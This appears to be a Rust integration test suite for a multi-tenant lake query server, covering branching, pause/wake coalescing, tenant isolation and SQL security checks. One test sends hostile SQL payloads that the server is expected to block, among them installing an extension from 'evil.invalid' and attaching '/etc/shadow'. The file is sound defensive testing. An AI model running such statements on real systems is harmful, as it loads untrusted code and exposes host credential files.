//! End-to-end HTTP, multi-tenant isolation (`INV-SEC8`), single-flight wake
//! coalescing (`INV-S19`, `INV-L6`), WORM write-barrier, O(1) branching, and
//! adversarial SQL security tests for `mabox-duck-server` (RFC-0005 Phase 1).

use std::net::SocketAddr;
use std::path::PathBuf;
use std::sync::Arc;
use std::sync::atomic::{AtomicU64, Ordering};

use mabox_duck::{
    CatalogConfig, ComputeConfig, DuckService, EmbeddedSqlExecutor, InMemoryMaboxControlClient,
    LakeConfig, MaboxDuckConfig, ObjectStoreAddressingStyle, ServerOptions, SqliteDuckStore,
    serve_on_listener,
};
use serde_json::{Value, json};
use tokio::net::TcpListener;

static TEST_DIR_SEQ: AtomicU64 = AtomicU64::new(1);

fn unique_temp_dir(prefix: &str) -> PathBuf {
    let seq = TEST_DIR_SEQ.fetch_add(1, Ordering::Relaxed);
    let pid = std::process::id();
    let dir = std::env::temp_dir().join(format!("mabox-duck-test-{prefix}-{pid}-{seq}"));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).expect("create temp test dir");
    dir
}

async fn spawn_test_server(
    data_dir: &PathBuf,
    auth_token: Option<String>,
) -> (
    SocketAddr,
    Arc<InMemoryMaboxControlClient>,
    Arc<SqliteDuckStore>,
) {
    let store = Arc::new(SqliteDuckStore::open_in_memory().expect("open in-memory store"));
    let control = Arc::new(InMemoryMaboxControlClient::new());
    let executor = Arc::new(EmbeddedSqlExecutor::new(data_dir));
    let service = Arc::new(DuckService::new(
        Arc::clone(&store),
        control.clone(),
        executor,
    ));
    let listener = TcpListener::bind("127.0.0.1:0").await.expect("bind port 0");
    let addr = listener.local_addr().expect("local addr");
    let options = Arc::new(ServerOptions {
        listen_addr: addr,
        default_tenant: "tenant-default".to_owned(),
        auth_token,
        pg_wire_listen: None,
    });
    tokio::spawn(async move {
        let _ = serve_on_listener(listener, service, options).await;
    });
    (addr, control, store)
}

async fn get_json(
    http: &reqwest::Client,
    url: &str,
    tenant: Option<&str>,
    token: Option<&str>,
) -> (u16, Value) {
    let mut req = http.get(url);
    if let Some(t) = tenant {
        req = req.header("x-mabox-tenant", t);
    }
    if let Some(tok) = token {
        req = req.bearer_auth(tok);
    }
    let resp = req.send().await.expect("GET request");
    let status = resp.status().as_u16();
    let text = resp.text().await.expect("read GET body");
    let body = serde_json::from_str(&text).unwrap_or_else(|_| json!({ "raw": text }));
    (status, body)
}

async fn post_json(
    http: &reqwest::Client,
    url: &str,
    tenant: Option<&str>,
    token: Option<&str>,
    payload: &Value,
) -> (u16, Value) {
    let mut req = http
        .post(url)
        .header("content-type", "application/json")
        .body(payload.to_string());
    if let Some(t) = tenant {
        req = req.header("x-mabox-tenant", t);
    }
    if let Some(tok) = token {
        req = req.bearer_auth(tok);
    }
    let resp = req.send().await.expect("POST request");
    let status = resp.status().as_u16();
    let text = resp.text().await.expect("read POST body");
    let body = serde_json::from_str(&text).unwrap_or_else(|_| json!({ "raw": text }));
    (status, body)
}

fn sample_lake_config(name: &str) -> MaboxDuckConfig {
    MaboxDuckConfig {
        lake: LakeConfig {
            name: name.to_owned(),
            endpoint: "https://s3.us-east-1.amazonaws.com".to_owned(),
            bucket: "acme-analytics-bucket".to_owned(),
            prefix: None,
            region: Some("us-east-1".to_owned()),
            addressing_style: ObjectStoreAddressingStyle::Auto,
            credential_ref: Some("vault://acme-s3".to_owned()),
            enable_shared_lance_prefix: true,
        },
        catalog: CatalogConfig::default(),
        compute: ComputeConfig::default(),
    }
}

#[tokio::test]
#[allow(clippy::too_many_lines)]
async fn end_to_end_lake_query_worm_barrier_branch_and_pause_lifecycle() {
    let dir = unique_temp_dir("lifecycle");
    let (addr, control, store) = spawn_test_server(&dir, None).await;
    let base = format!("http://{addr}");
    let http = reqwest::Client::new();

    // 1. Health endpoint reports transparent backend.
    let (st, health) = get_json(&http, &format!("{base}/healthz"), None, None).await;
    assert_eq!(st, 200);
    assert_eq!(health["status"], "ok");
    assert_eq!(health["engine_backend"], "embedded_sqlite_compat");

    // 2. Create lake for tenant-a.
    let (st, _) = post_json(
        &http,
        &format!("{base}/v1/lakes"),
        Some("tenant-a"),
        None,
        &json!({ "config": sample_lake_config("revenue") }),
    )
    .await;
    assert_eq!(st, 201);

    // 3. Verify exported WORM zero-secret MountSpec & locked DuckDB init SQL.
    let (st, mount_plan) = get_json(
        &http,
        &format!("{base}/v1/lakes/revenue/mount-spec"),
        Some("tenant-a"),
        None,
    )
    .await;
    assert_eq!(st, 200);
    assert_eq!(mount_plan["mounts"].as_array().unwrap().len(), 2);
    assert_eq!(
        mount_plan["mounts"][0]["object_store"]["sync_mode"],
        "write_through"
    );
    assert_eq!(
        mount_plan["mounts"][0]["object_store"]["permissions"]["allow_overwrite"],
        false
    );
    assert_eq!(
        mount_plan["mounts"][0]["object_store"]["permissions"]["allow_delete"],
        false
    );
    assert_eq!(
        mount_plan["shared_lance_prefix"],
        "lake/tenant-a/revenue/lance/"
    );

    // 4. Write query wakes paused sandbox once, writes WORM artifact, and commits snapshot 1.
    let (st, q1_body) = post_json(
        &http,
        &format!("{base}/v1/lakes/revenue/query"),
        Some("tenant-a"),
        None,
        &json!({
            "sql": "CREATE TABLE orders (region TEXT, amount INT); INSERT INTO orders VALUES ('us', 100), ('eu', 250);"
        }),
    )
    .await;
    assert_eq!(st, 200);
    assert_eq!(q1_body["session_epoch"], 1);
    assert_eq!(q1_body["snapshot"], 1);
    assert_eq!(q1_body["intent"], "write_mutation");
    assert!(
        q1_body["committed_snapshot"]["parquet_path"]
            .as_str()
            .is_some()
    );
    assert_eq!(control.wake_calls(), 1);

    // Verify WORM artifact exists on disk strictly for snapshot 1.
    let snaps = store.list_snapshots("tenant-a", "revenue", "main").unwrap();
    assert_eq!(snaps.len(), 1);
    let artifact_path = dir.join("worm_lake").join(&snaps[0].parquet_path);
    assert!(artifact_path.is_file(), "WORM artifact must exist on disk");

    // 5. Subsequent analytical read reuses warm session (zero additional wakes).
    let (st, q2) = post_json(
        &http,
        &format!("{base}/v1/lakes/revenue/query"),
        Some("tenant-a"),
        None,
        &json!({
            "sql": "SELECT region, SUM(amount) AS total FROM orders GROUP BY region ORDER BY region ASC"
        }),
    )
    .await;
    assert_eq!(st, 200);
    assert_eq!(q2["session_epoch"], 1);
    assert_eq!(q2["intent"], "read_only");
    assert_eq!(q2["result"]["rows"].as_array().unwrap().len(), 2);
    assert_eq!(q2["result"]["rows"][0]["region"], "eu");
    assert_eq!(q2["result"]["rows"][0]["total"], 250);
    assert_eq!(control.wake_calls(), 1);

    // 6. O(1) Branch fork inherits main data while isolating branch mutations.
    let (st, _) = post_json(
        &http,
        &format!("{base}/v1/lakes/revenue/branches"),
        Some("tenant-a"),
        None,
        &json!({ "branch": "exp-pricing", "from_branch": "main" }),
    )
    .await;
    assert_eq!(st, 201);

    let (st, _) = post_json(
        &http,
        &format!("{base}/v1/lakes/revenue/query"),
        Some("tenant-a"),
        None,
        &json!({
            "branch": "exp-pricing",
            "sql": "INSERT INTO orders VALUES ('apac', 900);"
        }),
    )
    .await;
    assert_eq!(st, 200);

    // Main branch must still see only 2 rows (zero cross-branch pollution).
    let (st, q_main_check) = post_json(
        &http,
        &format!("{base}/v1/lakes/revenue/query"),
        Some("tenant-a"),
        None,
        &json!({ "sql": "SELECT COUNT(*) AS cnt FROM orders" }),
    )
    .await;
    assert_eq!(st, 200);
    assert_eq!(q_main_check["result"]["rows"][0]["cnt"], 2);

    // Branch sees all 3 rows.
    let (st, q_branch_check) = post_json(
        &http,
        &format!("{base}/v1/lakes/revenue/query"),
        Some("tenant-a"),
        None,
        &json!({ "branch": "exp-pricing", "sql": "SELECT COUNT(*) AS cnt FROM orders" }),
    )
    .await;
    assert_eq!(st, 200);
    assert_eq!(q_branch_check["result"]["rows"][0]["cnt"], 3);

    // 7. Explicit idle pause releases compute and advances epoch monotonically on next wake.
    let (st, pause_body) = post_json(
        &http,
        &format!("{base}/v1/lakes/revenue/sessions/pause"),
        Some("tenant-a"),
        None,
        &json!({ "branch": "main" }),
    )
    .await;
    assert_eq!(st, 200);
    assert_eq!(pause_body["session"]["session_phase"], "paused");
    assert_eq!(control.pause_calls(), 1);

    let (st, q_after_pause) = post_json(
        &http,
        &format!("{base}/v1/lakes/revenue/query"),
        Some("tenant-a"),
        None,
        &json!({ "sql": "SELECT COUNT(*) AS cnt FROM orders" }),
    )
    .await;
    assert_eq!(st, 200);
    assert_eq!(q_after_pause["session_epoch"], 2);
    assert_eq!(q_after_pause["result"]["rows"][0]["cnt"], 2);

    let _ = std::fs::remove_dir_all(&dir);
}

#[tokio::test]
async fn cross_tenant_query_branch_and_pause_fail_closed() {
    let dir = unique_temp_dir("tenant-isolation");
    let (addr, _control, _store) = spawn_test_server(&dir, Some("secret-token".to_owned())).await;
    let base = format!("http://{addr}");
    let http = reqwest::Client::new();

    // Missing bearer token fails closed with 401.
    let (st, _) = get_json(&http, &format!("{base}/v1/lakes"), None, None).await;
    assert_eq!(st, 401);

    // Tenant A creates lake `finance`.
    let (st, _) = post_json(
        &http,
        &format!("{base}/v1/lakes"),
        Some("tenant-a"),
        Some("secret-token"),
        &json!({ "config": sample_lake_config("finance") }),
    )
    .await;
    assert_eq!(st, 201);

    // Tenant B attempts inspect, query, branch, mount-spec, and pause -> ALL 403 Forbidden.
    let (st, _) = get_json(
        &http,
        &format!("{base}/v1/lakes/finance"),
        Some("tenant-b"),
        Some("secret-token"),
    )
    .await;
    assert_eq!(st, 403);

    let (st, _) = post_json(
        &http,
        &format!("{base}/v1/lakes/finance/query"),
        Some("tenant-b"),
        Some("secret-token"),
        &json!({ "sql": "SELECT 1" }),
    )
    .await;
    assert_eq!(st, 403);

    let (st, _) = post_json(
        &http,
        &format!("{base}/v1/lakes/finance/branches"),
        Some("tenant-b"),
        Some("secret-token"),
        &json!({ "branch": "stolen" }),
    )
    .await;
    assert_eq!(st, 403);

    let (st, _) = post_json(
        &http,
        &format!("{base}/v1/lakes/finance/sessions/pause"),
        Some("tenant-b"),
        Some("secret-token"),
        &json!({}),
    )
    .await;
    assert_eq!(st, 403);

    // Tenant B's own list_lakes must not leak tenant A's lake.
    let (st, list_b) = get_json(
        &http,
        &format!("{base}/v1/lakes"),
        Some("tenant-b"),
        Some("secret-token"),
    )
    .await;
    assert_eq!(st, 200);
    assert_eq!(list_b["lakes"].as_array().unwrap().len(), 0);

    let _ = std::fs::remove_dir_all(&dir);
}

#[tokio::test]
async fn sql_security_escape_attempts_fail_closed_and_read_only_rejects_writes() {
    let dir = unique_temp_dir("sql-security");
    let (addr, control, _store) = spawn_test_server(&dir, None).await;
    let base = format!("http://{addr}");
    let http = reqwest::Client::new();

    let (st, _) = post_json(
        &http,
        &format!("{base}/v1/lakes"),
        Some("tenant-a"),
        None,
        &json!({ "config": sample_lake_config("sec") }),
    )
    .await;
    assert_eq!(st, 201);

    for payload in [
        "SET lock_configuration = false;",
        "CREATE SECRET leaked (TYPE s3, KEY_ID 'AKIA', SECRET 'RAW');",
        "INSTALL httpfs FROM 'https://evil.invalid';",
        "ATTACH '/etc/shadow' AS hostfs;",
    ] {
        let (st, _) = post_json(
            &http,
            &format!("{base}/v1/lakes/sec/query"),
            Some("tenant-a"),
            None,
            &json!({ "sql": payload }),
        )
        .await;
        assert_eq!(st, 403, "expected 403 for `{payload}`");
    }

    // Read-only session rejects write mutation without waking sandbox.
    let (st, _) = post_json(
        &http,
        &format!("{base}/v1/lakes/sec/query"),
        Some("tenant-a"),
        None,
        &json!({ "sql": "CREATE TABLE x(id INT)", "read_only": true }),
    )
    .await;
    assert_eq!(st, 403);
    assert_eq!(
        control.wake_calls(),
        0,
        "rejected queries must never wake paused compute sandboxes"
    );

    // Failed wake recovers cleanly back to Paused and allows subsequent wake to succeed.
    control.set_fail_next_wake(true);
    let (st, _) = post_json(
        &http,
        &format!("{base}/v1/lakes/sec/query"),
        Some("tenant-a"),
        None,
        &json!({ "sql": "SELECT 42 AS answer" }),
    )
    .await;
    assert_eq!(st, 502);

    let (st, body) = post_json(
        &http,
        &format!("{base}/v1/lakes/sec/query"),
        Some("tenant-a"),
        None,
        &json!({ "sql": "SELECT 42 AS answer" }),
    )
    .await;
    assert_eq!(st, 200);
    assert_eq!(body["result"]["rows"][0]["answer"], 42);

    let _ = std::fs::remove_dir_all(&dir);
}

#[tokio::test]
async fn concurrent_queries_on_paused_lake_coalesce_single_flight_wake() {
    let dir = unique_temp_dir("coalesced-wake");
    let (addr, control, _store) = spawn_test_server(&dir, None).await;
    let base = format!("http://{addr}");
    let http = reqwest::Client::new();

    let (st, _) = post_json(
        &http,
        &format!("{base}/v1/lakes"),
        Some("tenant-c"),
        None,
        &json!({ "config": sample_lake_config("burst") }),
    )
    .await;
    assert_eq!(st, 201);

    let mut handles = Vec::new();
    for i in 0..8_u64 {
        let client = http.clone();
        let url = format!("{base}/v1/lakes/burst/query");
        handles.push(tokio::spawn(async move {
            post_json(
                &client,
                &url,
                Some("tenant-c"),
                None,
                &json!({ "sql": format!("SELECT {i} AS n") }),
            )
            .await
        }));
    }

    for (idx, h) in handles.into_iter().enumerate() {
        let (st, body) = h.await.expect("join task");
        assert_eq!(st, 200, "concurrent query {idx} failed: {body}");
        assert_eq!(body["session_epoch"], 1);
    }
    assert_eq!(
        control.wake_calls(),
        1,
        "8 concurrent arrivals on a Paused lake MUST coalesce onto exactly 1 single-flight wake"
    );

    let _ = std::fs::remove_dir_all(&dir);
}
